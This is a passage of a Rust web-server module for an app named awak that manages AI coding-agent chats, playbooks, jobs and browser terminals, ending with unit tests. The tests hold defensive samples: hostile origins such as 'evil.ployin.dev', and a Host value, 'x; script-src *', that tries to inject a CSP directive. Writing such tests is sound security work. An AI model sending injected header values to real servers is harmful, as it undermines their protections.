    Ok(Json(update_json(&web.app)))
}

/// What is new after an update, put away.
async fn whats_new_dismiss() -> StatusCode {
    crate::update::dismiss_whats_new();
    StatusCode::NO_CONTENT
}

/// Starts the server again (on the version installed); the page reconnects.
async fn update_restart(State(web): State<Web>) -> StatusCode {
    let app = web.app.clone();
    tokio::spawn(async move {
        tokio::time::sleep(Duration::from_millis(300)).await;
        crate::update::restart(&app);
    });
    StatusCode::ACCEPTED
}

/// The awak for Teams extension, as this server sees it.
async fn extension_status() -> Json<Value> {
    Json(json!({"connected": crate::ext::connected(), "connecting": crate::ext::connecting(), "outdated": crate::ext::outdated(), "note": crate::ext::outdated_note()}))
}

#[derive(Deserialize)]
struct RestoreBody {
    /// A backup file on the machine the server runs on.
    path: String,
}

/// Restores a backup: awak starts again and restores it before anything
/// else (backup::schedule_restore).
async fn restore(State(web): State<Web>, Json(b): Json<RestoreBody>) -> Res<StatusCode> {
    let file = ops::expand(b.path.trim().trim_matches(['"', '\'']));
    crate::backup::schedule_restore(&web.app.data, FsPath::new(&file)).map_err(|e| bad(format!("{e:#}")))?;
    let app = web.app.clone();
    tokio::spawn(async move {
        tokio::time::sleep(Duration::from_millis(300)).await;
        crate::update::restart(&app);
    });
    Ok(StatusCode::ACCEPTED)
}

#[derive(Deserialize)]
struct WrittenBody {
    path: String,
}

/// A file the chat wrote or edited (its Outputs panel): only one its log
/// has a Write/Edit for. Images show; anything else downloads.
async fn written_file(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<WrittenBody>) -> Res<Response> {
    let log = tokio::fs::read_to_string(web.app.log_path(&id)).await.map_err(|_| missing("workspace"))?;
    let wrote = log.lines().filter_map(|l| serde_json::from_str::<Value>(l).ok()).any(|v| {
        v["type"] == "assistant"
            && v["message"]["content"]
                .as_array()
                .into_iter()
                .flatten()
                .any(|c| c["type"] == "tool_use" && crate::outputs::written_file(c["name"].as_str().unwrap_or(""), &c["input"]).as_deref() == Some(b.path.as_str()))
    });
    if !wrote {
        return Err((StatusCode::FORBIDDEN, "not a file this chat wrote".into()));
    }
    let path = std::path::PathBuf::from(&b.path);
    let meta = tokio::fs::metadata(&path).await.map_err(|_| (StatusCode::NOT_FOUND, "the file is not there any more".to_string()))?;
    if !meta.is_file() || meta.len() > 50 * 1024 * 1024 {
        return Err(bad("not a file, or bigger than 50 MB"));
    }
    let bytes = tokio::fs::read(&path).await.map_err(bad)?;
    let name = path.file_name().map(|n| n.to_string_lossy().replace('"', "")).unwrap_or_else(|| "file".into());
    let image = crate::uploads::is_image(&path);
    let mime = mime_guess::from_path(&path).first_or_octet_stream();
    let disposition = if image { "inline".to_string() } else { format!("attachment; filename=\"{name}\"") };
    let ctype = if image { mime.essence_str().to_string() } else { "application/octet-stream".into() };
    Ok(([(header::CONTENT_TYPE, ctype), (header::CONTENT_DISPOSITION, disposition)], bytes).into_response())
}

fn skill_json(s: &crate::skills::Skill) -> Value {
    let (kind, label) = match &s.place {
        crate::skills::Place::Everywhere => (if s.made.is_some() { "made" } else { "yours" }, ""),
        crate::skills::Place::Plugin(p) => ("plugin", p.as_str()),
        crate::skills::Place::Project(p) => ("project", p.as_str()),
    };
    json!({"name": s.name, "command": s.command(), "description": s.description, "path": s.path, "kind": kind, "label": label, "group": s.group(), "accounts": s.accounts, "made": s.made})
}

async fn skills_list(State(web): State<Web>) -> Json<Value> {
    let list: Vec<Value> = crate::skills::list(&web.app).iter().map(skill_json).collect();
    Json(json!({"skills": list, "drafts": crate::skills::drafts(&web.app)}))
}

#[derive(Deserialize)]
struct SkillPath {
    path: std::path::PathBuf,
}

async fn skill_read(State(web): State<Web>, Json(b): Json<SkillPath>) -> Res<Json<Value>> {
    Ok(Json(json!({"text": crate::skills::read(&web.app, &b.path).map_err(bad)?})))
}

async fn skill_delete(State(web): State<Web>, Json(b): Json<SkillPath>) -> Res<StatusCode> {
    crate::skills::delete(&web.app, &b.path).map_err(bad)?;
    Ok(StatusCode::NO_CONTENT)
}

#[derive(Deserialize)]
struct SkillSave {
    /// For all projects (else the chat's project).
    everywhere: bool,
}

async fn skill_save(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<SkillSave>) -> Res<Json<Value>> {
    let file = crate::skills::save(&web.app, &id, b.everywhere).map_err(bad)?;
    Ok(Json(json!({"file": file})))
}

async fn skill_discard(State(web): State<Web>, Path(id): Path<String>) -> Res<StatusCode> {
    crate::skills::discard(&web.app, &id).map_err(bad)?;
    Ok(StatusCode::NO_CONTENT)
}

/// Knowledge → Playbooks: the playbooks, runs (with each repository's
/// cost so far), drafts to review and repetitive work noticed.
async fn playbooks_list(State(web): State<Web>) -> Json<Value> {
    let app = web.app.clone();
    let (list, bad, suggestions) = tokio::task::spawn_blocking(move || {
        let (l, b) = crate::playbooks::list_all(&app.data);
        (l, b, crate::learn::suggestions(&app))
    })
    .await
    .unwrap_or_default();
    let runs = crate::playbooks::runs(&web.app);
    let costs: serde_json::Map<String, Value> = runs.iter().map(|r| (r.id.clone(), json!(r.lanes.iter().map(|l| crate::playbooks::lane_cost(&web.app, l)).collect::<Vec<_>>()))).collect();
    let bad: Vec<Value> = bad.iter().map(|(n, e)| json!({"name": n, "error": e})).collect();
    Json(json!({"playbooks": list, "bad": bad, "runs": runs, "costs": costs, "drafts": crate::learn::drafts(&web.app), "suggestions": suggestions.iter().map(crate::learn::to_json).collect::<Vec<_>>()}))
}

#[derive(Deserialize)]
struct PlaybookName {
    name: String,
}

async fn playbook_text(State(web): State<Web>, Json(b): Json<PlaybookName>) -> Res<Json<Value>> {
    Ok(Json(json!({"text": crate::playbooks::text(&web.app.data, &b.name).map_err(bad)?})))
}

#[derive(Deserialize)]
struct PlaybookSave {
    text: String,
    #[serde(default)]
    previous: Option<String>,
    /// Only check it.
    #[serde(default)]
    check: bool,
}

async fn playbook_save(State(web): State<Web>, Json(b): Json<PlaybookSave>) -> Res<Json<Value>> {
    if b.check {
        return Ok(Json(json!({"error": crate::playbooks::parse(&b.text).err().map(|e| e.to_string())})));
    }
    Ok(Json(serde_json::to_value(crate::playbooks::save(&web.app.data, &b.text, b.previous.as_deref()).map_err(bad)?).map_err(bad)?))
}

async fn playbook_delete(State(web): State<Web>, Json(b): Json<PlaybookName>) -> Res<StatusCode> {
    crate::playbooks::delete(&web.app.data, &b.name).map_err(bad)?;
    Ok(StatusCode::NO_CONTENT)
}

/// The run dialog's starting point: the repositories learning left ticked,
/// the others offered, the parameters' defaults, the model.
async fn playbook_dialog(State(web): State<Web>, Json(b): Json<PlaybookName>) -> Res<Json<Value>> {
    let p = crate::playbooks::load(&web.app.data, &b.name).map_err(bad)?;
    let app = web.app.clone();
    let p2 = p.clone();
    let (pre, known) = tokio::task::spawn_blocking(move || (crate::playbooks::preselect(&app, &p2), crate::playbooks::known_repos(&app))).await.map_err(bad)?;
    let mut repos: Vec<Value> = pre.iter().map(|r| json!({"path": r, "on": true})).collect();
    repos.extend(known.iter().filter(|r| !pre.contains(r)).map(|r| json!({"path": r, "on": false})));
    let s = web.app.settings();
    Ok(Json(json!({
        "playbook": p, "repos": repos,
        "params": p.params.iter().map(|x| (x.name.clone(), json!(x.default))).collect::<serde_json::Map<_, _>>(),
        "model": p.model.clone().unwrap_or(s.crew_worker_model),
        "concurrency": p.concurrency.unwrap_or(s.crew_max_subagents.max(1)),
        "pilot": p.pilot.unwrap_or(if pre.len() > 3 { 2 } else { 0 }),
    })))
}

async fn playbook_run(State(web): State<Web>, Json(b): Json<crate::playbooks::RunAsk>) -> Res<Json<Value>> {
    Ok(Json(serde_json::to_value(crate::playbooks::start(&web.app, b).map_err(bad)?).map_err(bad)?))
}

#[derive(Deserialize, Default)]
struct RunDo {
    #[serde(default)]
    repo: Option<String>,
}

async fn playbook_run_do(State(web): State<Web>, Path((id, what)): Path<(String, String)>, b: Option<Json<RunDo>>) -> Res<Json<Value>> {
    let b = b.map(|j| j.0).unwrap_or_default();
    let n = match what.as_str() {
        "ok" => crate::playbooks::approve(&web.app, &id, b.repo.as_deref()).map_err(bad)?,
        "continue" => crate::playbooks::go_on(&web.app, &id).map_err(bad)?,
        "stop" => crate::playbooks::stop(&web.app, &id).map(|_| 0).map_err(bad)?,
        "forget" => crate::playbooks::forget(&web.app, &id).map(|_| 0).map_err(bad)?,
        _ => return Err(missing("action")),
    };
    Ok(Json(json!({"n": n})))
}

/// A suggestion: what learning it costs, learn it (one agent turn), dismiss it.
async fn playbook_suggestion(State(web): State<Web>, Path((key, what)): Path<(String, String)>) -> Res<Json<Value>> {
    match what.as_str() {
        "cost" => {
            let app = web.app.clone();
            let r = tokio::task::spawn_blocking(move || {
                let s = crate::learn::suggestions(&app).into_iter().find(|s| s.key == key)?;
                Some(crate::learn::estimate(&app, &crate::learn::prompt(&app, &s)))
            })
            .await
            .map_err(bad)?
            .ok_or_else(|| missing("suggestion"))?;
            Ok(Json(json!({"tokens": r.0, "usd": r.1})))
        }
        "learn" => Ok(Json(json!({"workspace": crate::learn::learn(&web.app, &key).await.map_err(bad)?.id}))),
        "dismiss" => {
            crate::learn::dismiss(&web.app, &key);
            Ok(Json(json!({})))
        }
        _ => Err(missing("action")),
    }
}

#[derive(Deserialize, Default)]
struct DraftSave {
    #[serde(default)]
    text: Option<String>,
}

async fn playbook_draft(State(web): State<Web>, Path((id, what)): Path<(String, String)>, b: Option<Json<DraftSave>>) -> Res<Json<Value>> {
    match what.as_str() {
        "save" => {
            let b = b.map(|j| j.0).unwrap_or_default();
            Ok(Json(serde_json::to_value(crate::learn::save_draft(&web.app, &id, b.text.as_deref()).map_err(bad)?).map_err(bad)?))
        }
        "discard" => {
            crate::learn::discard_draft(&web.app, &id);
            Ok(Json(json!({})))
        }
        _ => Err(missing("action")),
    }
}

/// The chat drafts a skill of what it did (skills::ASK).
async fn make_skill(State(web): State<Web>, Path(id): Path<String>) -> Res<StatusCode> {
    let w = web.app.get(&id).ok_or_else(|| missing("workspace"))?;
    ops::send(&web.app, &w.id, crate::skills::ASK, None, false, None).await.map_err(bad)?;
    Ok(StatusCode::NO_CONTENT)
}

async fn reply_discard(State(web): State<Web>, Path(id): Path<String>) -> Res<Json<Value>> {
    let r = crate::replies::discard(&web.app, &id).map_err(bad)?;
    Ok(Json(serde_json::to_value(r).unwrap_or_default()))
}

/// One never confirmed: the user saw it in the conversation.
async fn reply_posted(State(web): State<Web>, Path(id): Path<String>) -> Res<Json<Value>> {
    let r = crate::replies::posted(&web.app, &id).map_err(bad)?;
    Ok(Json(serde_json::to_value(r).unwrap_or_default()))
}

async fn reply_restore(State(web): State<Web>, Path(id): Path<String>) -> Res<Json<Value>> {
    let r = crate::replies::restore(&web.app, &id).map_err(bad)?;
    Ok(Json(serde_json::to_value(r).unwrap_or_default()))
}

#[derive(Deserialize)]
struct RenameJob {
    title: String,
}

async fn job_rename(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<RenameJob>) -> Res<Json<Value>> {
    let j = crew::rename_job(&web.app, &id, &b.title).map_err(bad)?;
    Ok(Json(serde_json::to_value(j).unwrap_or_default()))
}

#[derive(Deserialize)]
struct MoveBody {
    crew: String,
}

/// Hands a job to another crew member.
async fn job_move(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<MoveBody>) -> Res<Json<Value>> {
    let j = crew::move_job(&web.app, &id, &b.crew).map_err(bad)?;
    Ok(Json(serde_json::to_value(j).unwrap_or_default()))
}

#[derive(Deserialize)]
struct TreeRemove {
    /// Also over uncommitted changes (the second confirmation).
    #[serde(default)]
    force: bool,
}

/// Removes a finished job's worktree (its card's "Remove worktree").
async fn job_tree_remove(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<TreeRemove>) -> Res<Json<Value>> {
    let app = web.app.clone();
    let j = tokio::task::spawn_blocking(move || crew::remove_tree(&app, &id, b.force)).await.map_err(bad)?.map_err(bad)?;
    Ok(Json(serde_json::to_value(j).unwrap_or_default()))
}

#[derive(Deserialize)]
struct PinBody {
    pinned: bool,
}

async fn job_pin(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<PinBody>) -> Res<StatusCode> {
    crew::set_pinned(&web.app, &id, b.pinned).map_err(bad)?;
    Ok(StatusCode::NO_CONTENT)
}

#[derive(Deserialize)]
struct LetGo {
    /// Crew member who takes over the unfinished jobs; none: stop them.
    to: Option<String>,
}

async fn let_go(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<LetGo>) -> Res<StatusCode> {
    let h = match b.to.filter(|t| !t.is_empty()) {
        Some(t) => Handover::To(t),
        None => Handover::Stop,
    };
    crew::let_go(&web.app, &id, h).map_err(bad)?;
    Ok(StatusCode::NO_CONTENT)
}

fn has_job(web: &Web, id: &str) -> bool {
    web.app.jobs.lock().unwrap().iter().any(|j| j.id == id)
}

#[derive(Deserialize)]
struct Feedback {
    feedback: String,
}

async fn job_send_back(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<Feedback>) -> Res<StatusCode> {
    if b.feedback.trim().is_empty() {
        return Err(bad("say what to change"));
    }
    crew::send_back(&web.app, &id, &b.feedback).await.map_err(bad)?;
    Ok(StatusCode::NO_CONTENT)
}

async fn job_delete(State(web): State<Web>, Path(id): Path<String>) -> Res<StatusCode> {
    if !has_job(&web, &id) {
        return Err(missing("job"));
    }
    crew::delete_job(&web.app, &id);
    Ok(StatusCode::NO_CONTENT)
}

async fn push_sub(State(web): State<Web>, Json(s): Json<Sub>) -> Res<StatusCode> {
    if !s.endpoint.starts_with("https://") {
        return Err(bad("bad push endpoint"));
    }
    web.push.subscribe(s);
    Ok(StatusCode::NO_CONTENT)
}

#[derive(Deserialize)]
struct Endpoint {
    endpoint: String,
}

async fn push_unsub(State(web): State<Web>, Json(e): Json<Endpoint>) -> StatusCode {
    web.push.unsubscribe(&e.endpoint);
    StatusCode::NO_CONTENT
}

async fn push_test(State(web): State<Web>) -> StatusCode {
    web.push.send("awak", "Notifications work on this device.", None).await;
    StatusCode::NO_CONTENT
}

async fn account_status(State(web): State<Web>, Path(id): Path<String>) -> Res<Json<ops::AccountStatus>> {
    Ok(Json(ops::account_status(&web.app, &id).await.map_err(bad)?))
}

async fn account_login(State(web): State<Web>, Path(id): Path<String>) -> Res<Json<Value>> {
    // Codex: a device code. The link and code go back to the page; the
    // sign-in finishes in the background once the user enters it.
    if web.app.agent_of(Some(&id)) == crate::agent::Agent::Codex {
        let login = crate::codex::login_start(&web.app, &id).await.map_err(bad)?;
        let (app, id) = (web.app.clone(), id.clone());
        tokio::spawn(async move {
            if let Err(e) = crate::codex::login_wait(&app, &id).await {
                tracing::info!("codex sign-in for {id}: {e}");
            }
        });
        return Ok(Json(json!({"codex": login})));
    }
    let w = ops::account_login(&web.app, &id).await.map_err(bad)?;
    Ok(Json(serde_json::to_value(w).unwrap_or_default()))
}

#[derive(Deserialize)]
struct RagQuery {
    query: String,
    k: Option<usize>,
    scope: Option<String>,
    workspace: Option<String>,
}

async fn rag_search(State(web): State<Web>, Json(q): Json<RagQuery>) -> Res<Json<Value>> {
    let scope = q.scope.as_deref().unwrap_or(if q.workspace.is_some() { "all" } else { "knowledge" });
    let hits = ops::rag_search(&web.app, q.workspace.as_deref(), &q.query, q.k.unwrap_or(10), scope).await.map_err(bad)?;
    Ok(Json(json!({"hits": hits})))
}

/// Indexes the knowledge folders now and lists every index.
async fn rag_status(State(web): State<Web>) -> Res<Json<Value>> {
    let roots = ops::rag_roots(&web.app, None, "knowledge");
    let a = web.app.clone();
    tokio::task::spawn_blocking(move || a.rag.refresh(&roots)).await.map_err(bad)?;
    Ok(Json(json!({"indexes": web.app.rag.status()})))
}

async fn bus(State(web): State<Web>, up: WebSocketUpgrade) -> Response {
    up.on_upgrade(move |s| bus_loop(web.app, s))
}

async fn bus_loop(app: Shared, mut socket: WebSocket) {
    let mut rx = app.tx.subscribe();
    let mut ping = tokio::time::interval(Duration::from_secs(25));
    loop {
        tokio::select! {
            m = rx.recv() => match m {
                Ok(out) => {
                    if matches!(out, Out::Done { .. }) { continue; }
                    let Ok(t) = serde_json::to_string(&out) else { continue };
                    if socket.send(Message::Text(t.into())).await.is_err() { break; }
                }
                Err(RecvError::Lagged(_)) => {
                    if socket.send(Message::Text(r#"{"t":"resync"}"#.into())).await.is_err() { break; }
                }
                Err(RecvError::Closed) => break,
            },
            _ = ping.tick() => {
                if socket.send(Message::Ping(Vec::new().into())).await.is_err() { break; }
            }
            m = socket.recv() => match m {
                Some(Ok(Message::Close(_))) | None | Some(Err(_)) => break,
                _ => {}
            },
        }
    }
}

async fn ws_term(State(web): State<Web>, Path(id): Path<String>, up: WebSocketUpgrade) -> Res<Response> {
    let w = web.app.get(&id).ok_or_else(|| missing("workspace"))?;
    if w.kind != Kind::Terminal {
        return Err(bad("not a terminal workspace"));
    }
    Ok(up.on_upgrade(move |s| term_loop(web.app, w.id, s)))
}

/// Attaches a browser terminal (xterm.js) to the workspace's terminal: as
/// a viewer of the terminal host (a session from awak 0.3: tmux, on a PTY
/// of its own). Messages from the browser: {"i": "keys"} and {"r": [cols, rows]}.
async fn term_loop(app: Shared, id: String, socket: WebSocket) {
    let Some(w) = app.get(&id) else { return };
    if !term::alive(&id) {
        let (a, w2) = (app.clone(), w.clone());
        if let Ok(Err(e)) = tokio::task::spawn_blocking(move || term::start(&a, &w2)).await {
            tracing::warn!("start terminal: {e}");
            return;
        }
    }
    let (out_tx, mut out_rx) = tokio::sync::mpsc::channel::<Vec<u8>>(64);
    let (mut input, mut resize, stop): Viewer = {
        let id2 = id.clone();
        match tokio::task::spawn_blocking(move || term::viewer(&id2, 100, 40)).await {
            Ok(Ok(Some(s))) => match host_viewer(s, out_tx) {
                Some(v) => v,
                None => return,
            },
            Ok(Ok(None)) => match pty_viewer(&id, out_tx) {
                Some(v) => v,
                None => return,
            },
            Ok(Err(e)) => {
                tracing::warn!("attach terminal: {e}");
                return;
            }
            Err(_) => return,
        }
    };
    let (mut sink, mut stream) = socket.split();
    let send_task = tokio::spawn(async move {
        while let Some(chunk) = out_rx.recv().await {
            if sink.send(Message::Binary(chunk.into())).await.is_err() {
                break;
            }
        }
        let _ = sink.close().await;
    });
    while let Some(Ok(msg)) = stream.next().await {
        let Message::Text(t) = msg else {
            if matches!(msg, Message::Close(_)) {
                break;
            }
            continue;
        };
        let Ok(v) = serde_json::from_str::<Value>(&t) else { continue };
        if let Some(s) = v["i"].as_str() {
            if !input(s.as_bytes()) {
                break;
            }
        } else if let Some(r) = v["r"].as_array() {
            let cols = r.first().and_then(Value::as_u64).unwrap_or(100).clamp(20, 500) as u16;
            let rows = r.get(1).and_then(Value::as_u64).unwrap_or(40).clamp(5, 200) as u16;
            resize(cols, rows);
        }
    }
    // Detaching leaves Claude running in the terminal host.
    stop();
    send_task.abort();
}

type Viewer = (Box<dyn FnMut(&[u8]) -> bool + Send>, Box<dyn FnMut(u16, u16) + Send>, Box<dyn FnOnce() + Send>);

/// A viewer of the terminal host: its output to `out`; keys and sizes to it.
fn host_viewer(s: std::os::unix::net::UnixStream, out: tokio::sync::mpsc::Sender<Vec<u8>>) -> Option<Viewer> {
    use crate::pty::{DATA, EXIT, SIZE, read_frame, size_payload, write_frame};
    let mut r = s.try_clone().ok()?;
    let _ = r.set_read_timeout(None);
    std::thread::spawn(move || {
        while let Ok((k, b)) = read_frame(&mut r) {
            if k == EXIT || (k == DATA && out.blocking_send(b).is_err()) {
                break;
            }
        }
    });
    let (mut w1, mut w2, w3) = (s.try_clone().ok()?, s.try_clone().ok()?, s);
    Some((
        Box::new(move |b: &[u8]| write_frame(&mut w1, DATA, b).is_ok()),
        Box::new(move |c, r| {
            let _ = write_frame(&mut w2, SIZE, &size_payload(c, r));
        }),
        Box::new(move || {
            let _ = w3.shutdown(std::net::Shutdown::Both);
        }),
    ))
}

/// A tmux session from awak 0.3: its attach command on a PTY of its own.
fn pty_viewer(id: &str, out: tokio::sync::mpsc::Sender<Vec<u8>>) -> Option<Viewer> {
    use portable_pty::{CommandBuilder, PtySize, native_pty_system};
    let pty = native_pty_system().openpty(PtySize { rows: 40, cols: 100, pixel_width: 0, pixel_height: 0 }).map_err(|e| tracing::warn!("openpty: {e}")).ok()?;
    let (prog, args) = term::attach_command(id);
    let mut cmd = CommandBuilder::new(prog);
    cmd.args(args);
    cmd.env("TERM", "xterm-256color");
    let mut child = pty.slave.spawn_command(cmd).map_err(|e| tracing::warn!("attach terminal: {e}")).ok()?;
    drop(pty.slave);
    let master = pty.master;
    let (Ok(mut reader), Ok(mut writer)) = (master.try_clone_reader(), master.take_writer()) else {
        let _ = child.kill();
        return None;
    };
    std::thread::spawn(move || {
        let mut buf = [0u8; 16384];
        loop {
            match reader.read(&mut buf) {
                Ok(0) | Err(_) => break,
                Ok(n) => {
                    if out.blocking_send(buf[..n].to_vec()).is_err() {
                        break;
                    }
                }
            }
        }
    });
    Some((
        Box::new(move |b: &[u8]| writer.write_all(b).is_ok()),
        Box::new(move |cols, rows| {
            let _ = master.resize(PtySize { rows, cols, pixel_width: 0, pixel_height: 0 });
        }),
        Box::new(move || {
            let _ = child.kill();
        }),
    ))
}

#[cfg(test)]
mod tests {

    /// Asked for at the same moment from many places on a first start: one
    /// token, the one in the file.
    #[test]
    fn one_token_however_many_ask_at_once() {
        let dir = crate::test_dir().join(format!("awak-token-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let got: Vec<String> = std::thread::scope(|s| {
            let hs: Vec<_> = (0..16).map(|_| s.spawn(|| super::token(&dir).unwrap())).collect();
            hs.into_iter().map(|h| h.join().unwrap()).collect()
        });
        let file = std::fs::read_to_string(dir.join("web-token")).unwrap();
        assert!(got.iter().all(|t| t == file.trim()), "{got:?} vs {file}");
        assert_eq!(std::fs::read_dir(&dir).unwrap().count(), 1, "no temporary files left");
        let _ = std::fs::remove_dir_all(&dir);
    }
    use super::*;

    /// The desktop window serves the web app on its own data, moves it to
    /// a new address, and stops it.
    #[tokio::test]
    async fn the_window_serves_the_web_app_and_stops() {
        let dir = crate::test_dir().join(format!("awak-window-web-{}", std::process::id()));
        let app = Arc::new(crate::app::App::load(dir.clone(), "claude".into(), String::new()).unwrap());
        let free = || std::net::TcpListener::bind("127.0.0.1:0").unwrap().local_addr().unwrap().to_string();
        let (a, b) = (free(), free());
        let get = |addr: String| async move { reqwest::get(format!("http://{addr}/")).await.map(|r| r.status().as_u16()) };
        assert_eq!(serve_window(app.clone(), a.clone()).await.unwrap(), a);
        assert_eq!(get(a.clone()).await.unwrap(), 200, "the web app's page");
        assert_eq!(window_status().0.as_deref(), Some(a.as_str()));
        // A new address: the old one stops listening.
        serve_window(app.clone(), b.clone()).await.unwrap();
        assert_eq!(get(b.clone()).await.unwrap(), 200);
        tokio::time::sleep(Duration::from_millis(200)).await;
        assert!(get(a.clone()).await.is_err(), "the old address is closed");
        // A taken address: an error that says so, and nothing serving.
        let taken = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let e = serve_window(app.clone(), taken.local_addr().unwrap().to_string()).await.unwrap_err();
        assert!(e.to_string().contains("cannot listen on"), "{e}");
        assert!(window_status().0.is_none() && window_status().1.is_some());
        stop_window();
        tokio::time::sleep(Duration::from_millis(200)).await;
        assert!(get(b).await.is_err(), "stopped");
        let _ = std::fs::remove_dir_all(&dir);
    }

    const HOST: Option<&str> = Some("awak-app.ployin.dev");

    #[test]
    fn own_origin_is_allowed() {
        assert!(origin_allowed("https://awak-app.ployin.dev", HOST, None, true, &[]));
        assert!(origin_allowed("https://AWAK-APP.ployin.dev/", HOST, None, true, &[]));
        // Straight to the server on the tailnet: plain http, host with port.
        assert!(origin_allowed("http://100.64.0.7:3300", Some("100.64.0.7:3300"), None, false, &[]));
        assert!(origin_allowed("https://awak-app.ployin.dev", Some("127.0.0.1:3300"), HOST, true, &[]));
    }

    #[test]
    fn other_sites_are_refused() {
        // Same site (cookie is sent), other origin: the attack this stops.
        assert!(!origin_allowed("https://evil.ployin.dev", HOST, None, true, &[]));
        assert!(!origin_allowed("https://awak-app.ployin.dev.evil.example", HOST, None, true, &[]));
        assert!(!origin_allowed("https://ployin.dev", HOST, None, true, &[]));
        assert!(!origin_allowed("null", HOST, None, true, &[]));
        assert!(!origin_allowed("", HOST, None, true, &[]));
        assert!(!origin_allowed("https://awak-app.ployin.dev", None, None, true, &[]));
        // http page of the same host behind an https proxy.
        assert!(!origin_allowed("http://awak-app.ployin.dev", HOST, None, true, &[]));
        assert!(!origin_allowed("ftp://awak-app.ployin.dev", HOST, None, false, &[]));
    }

    #[test]
    fn listed_origins_are_allowed() {
        let extra = vec!["https://awak.example.com".to_string()];
        assert!(origin_allowed("https://awak.example.com/", Some("127.0.0.1:3300"), None, true, &extra));
        assert!(!origin_allowed("https://other.example.com", Some("127.0.0.1:3300"), None, true, &extra));
    }

    #[test]
    fn lockout_is_per_address() {
        let mut f = Failures::default();
        for _ in 0..MAX_FAILURES {
            assert!(!f.locked("203.0.113.9"));
            f.fail("203.0.113.9");
        }
        assert!(f.locked("203.0.113.9"));
        // Someone else's wrong tokens do not keep the owner out.
        assert!(!f.locked("198.51.100.7"));
    }

    #[test]
    fn tracked_addresses_are_bounded() {
        let mut f = Failures::default();
        for i in 0..MAX_TRACKED + 50 {
            f.fail(&format!("10.0.{}.{}", i / 256, i % 256));
        }
        assert!(f.0.len() <= MAX_TRACKED);
    }

    #[test]
    fn client_ip_takes_the_first_address() {
        let mut h = HeaderMap::new();
        assert_eq!(client_ip(&h), "a direct connection");
        h.insert("x-forwarded-for", "203.0.113.9, 10.0.0.1".parse().unwrap());
        assert_eq!(client_ip(&h), "203.0.113.9");
        h.insert("cf-connecting-ip", "198.51.100.7".parse().unwrap());
        assert_eq!(client_ip(&h), "198.51.100.7");
    }

    #[test]
    fn csp_allows_only_this_server() {
        let c = csp(HOST);
        assert!(c.contains("img-src 'self' data: blob:;"));
        assert!(c.contains("connect-src 'self' wss://awak-app.ployin.dev ws://awak-app.ployin.dev;")); // nosemgrep: javascript.lang.security.detect-insecure-websocket.detect-insecure-websocket
        assert!(c.contains("frame-ancestors 'none'"));
        // A Host that could add directives is left out.
        assert!(csp(Some("x; script-src *")).contains("connect-src 'self';"));
        assert!(csp(None).contains("connect-src 'self';"));
    }
}
